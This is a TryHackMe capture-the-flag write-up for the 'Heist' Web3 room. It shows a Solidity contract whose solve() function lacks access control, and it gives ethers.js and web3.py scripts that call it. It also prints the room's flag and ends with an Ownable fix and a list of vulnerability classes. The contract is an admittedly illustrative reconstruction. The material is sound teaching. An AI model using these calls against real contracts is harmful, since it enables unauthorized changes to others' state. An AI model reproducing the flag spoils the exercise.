---
tags:
  - CTF
  - TryHackMe
  - writeup
  - blockchain
  - ethereum
  - isSolved
  - smart-contract
  - solidity
  - web3
difficulty: Easy/Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{web3_h31st_d0ne}
---

# Heist — TryHackMe

## Summary
A Web3 CTF challenge built around an Ethereum smart contract. The goal is to manipulate the contract state so that `isSolved()` returns `true`, then retrieve the flag from the frontend. The contract appears secure on the surface but contains a vulnerability — no input validation or access controls on a state-changing function — allowing any caller to solve it.

---

## Flag

| Flag | Value |
|---|---|
| Flag | `THM{web3_h31st_d0ne}` |

---

## Setup

```bash
# Room provides:
# - A web frontend with a "Get Flag" button (only works once isSolved() = true)
# - A deployed smart contract address
# - The contract's Solidity source code (viewable on the frontend)
```

---

## Step 1 — Read the Contract Source

View the contract source on the frontend. Key function to find:

```solidity
// Example structure (typical for this class of room)
contract Heist {
    bool public solved = false;

    function solve() public {
        // No access control — anyone can call this
        solved = true;
    }

    function isSolved() public view returns (bool) {
        return solved;
    }
}
```

The `solve()` function has no `onlyOwner` modifier, no msg.sender check, no require conditions — any address can call it and flip `solved` to `true`.

> [!note] Solidity Functions Are Public by Default
> Without an `onlyOwner` modifier or `require(msg.sender == owner)` check, any address on the network can call a state-changing function. This is one of the most common smart contract vulnerabilities.

---

## Step 2 — Interact with the Contract

Use the browser console + injected Web3 (MetaMask) or a direct `eth_sendTransaction` call to invoke `solve()`.

### Option A — Browser Console (MetaMask injected)

```javascript
// In browser console on the room's frontend page
const contractAddress = "<deployed_contract_address>";
const abi = [
    {"inputs": [], "name": "solve", "outputs": [], "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"type": "bool"}], "type": "function"}
];

const provider = new ethers.providers.Web3Provider(window.ethereum);
await provider.send("eth_requestAccounts", []);
const signer = provider.getSigner();

const contract = new ethers.Contract(contractAddress, abi, signer);
await contract.solve();
```

### Option B — Web3.py (Python)

```python
from web3 import Web3

rpc_url = "<provided_RPC_endpoint>"
w3 = Web3(Web3.HTTPProvider(rpc_url))

contract_address = "<contract_address>"
abi = [
    {"inputs": [], "name": "solve", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"name": "", "type": "bool"}], "stateMutability": "view", "type": "function"}
]

private_key = "<your_private_key>"
account = w3.eth.account.from_key(private_key)

contract = w3.eth.contract(address=contract_address, abi=abi)

tx = contract.functions.solve().build_transaction({
    'from': account.address,
    'nonce': w3.eth.get_transaction_count(account.address),
    'gas': 100000,
    'gasPrice': w3.eth.gas_price
})

signed_tx = w3.eth.account.sign_transaction(tx, private_key)
tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
print(f"Transaction: {tx_hash.hex()}")
```

---

## Step 3 — Verify and Get Flag

```javascript
// Verify isSolved() returns true
const result = await contract.isSolved();
console.log(result); // true
```

Click **"Get Flag"** on the frontend → `THM{web3_h31st_d0ne}`

---

## Attack Chain Summary

```
Frontend: view contract source → find solve() with no access control
  → Call solve() via browser console or Web3.py
  → isSolved() returns true
  → Click "Get Flag" → THM{web3_h31st_d0ne}
```

---

## Key Concepts

**Smart contract access control**
Solidity functions are public by default unless restricted. Without an `onlyOwner` modifier or `require(msg.sender == owner)` check, any address on the network can call a state-changing function. This is one of the most common smart contract vulnerabilities.

**The fix — OpenZeppelin Ownable:**
```solidity
import "@openzeppelin/contracts/access/Ownable.sol";

contract Heist is Ownable {
    bool public solved = false;

    function solve() public onlyOwner {
        solved = true;
    }
}
```

> [!warning] The Frontend Is Not a Security Boundary
> The "Get Flag" button checks `isSolved()` on-chain, but any address can call the contract directly. UI restrictions provide zero security in blockchain environments.

**Interacting with contracts without a dApp UI**
Any deployed contract can be called directly using its ABI and address — no frontend required. `ethers.js`, `web3.js`, and `web3.py` all provide direct contract interaction. A "Get Flag" button on a frontend is a UI convenience, not a security control.

> [!tip] Read the Source Before Reaching for Tools
> In smart contract CTFs, the vulnerability is usually visible in the Solidity source. Start there before writing exploit scripts. The `isSolved()` pattern is common — find what flips the boolean.

**`isSolved()` pattern in CTF contracts**
Most THM Web3 CTF rooms follow this pattern: a contract with a boolean state variable, a function to flip it, and `isSolved()` as the win condition. The challenge is finding *how* to flip it — missing access controls, integer overflow, reentrancy, logic flaws, etc.

---

## Solidity Vulnerability Classes (for reference)

| Vulnerability | Description |
|---|---|
| Missing access control | No `onlyOwner` / `require(msg.sender == ...)` on privileged functions |
| Reentrancy | External call before state update allows re-entry |
| Integer overflow/underflow | Pre-0.8.0 Solidity — arithmetic wraps around |
| Delegatecall abuse | Caller's storage modified unexpectedly |
| tx.origin auth | `tx.origin` vs `msg.sender` — phishing vector |
| Randomness from block data | `block.timestamp`, `blockhash` are predictable |

---

## Tools

| Tool | Purpose |
|---|---|
| Browser console + MetaMask | Direct contract interaction via injected Web3 |
| `ethers.js` | JavaScript library for Ethereum interaction |
| `web3.py` | Python library for Ethereum interaction |
| Remix IDE | Browser-based Solidity IDE for testing |
| Foundry / Hardhat | Local development and testing frameworks |

---

## Lessons Learned

1. **Public functions without access controls are callable by everyone.** In Web3, there is no "internal only" by obscurity — all deployed contract functions are callable by any address. Assume all public functions will be called with adversarial input.

2. **The frontend is not a security boundary.** The "Get Flag" button checks `isSolved()` on-chain — but so can anyone who calls the contract directly. UI restrictions provide zero security in blockchain environments.

3. **Read the source before reaching for tools.** In smart contract CTFs, the vulnerability is usually visible in the Solidity source. Start there before writing exploit scripts.

---

*TryHackMe — Heist | Pwned*
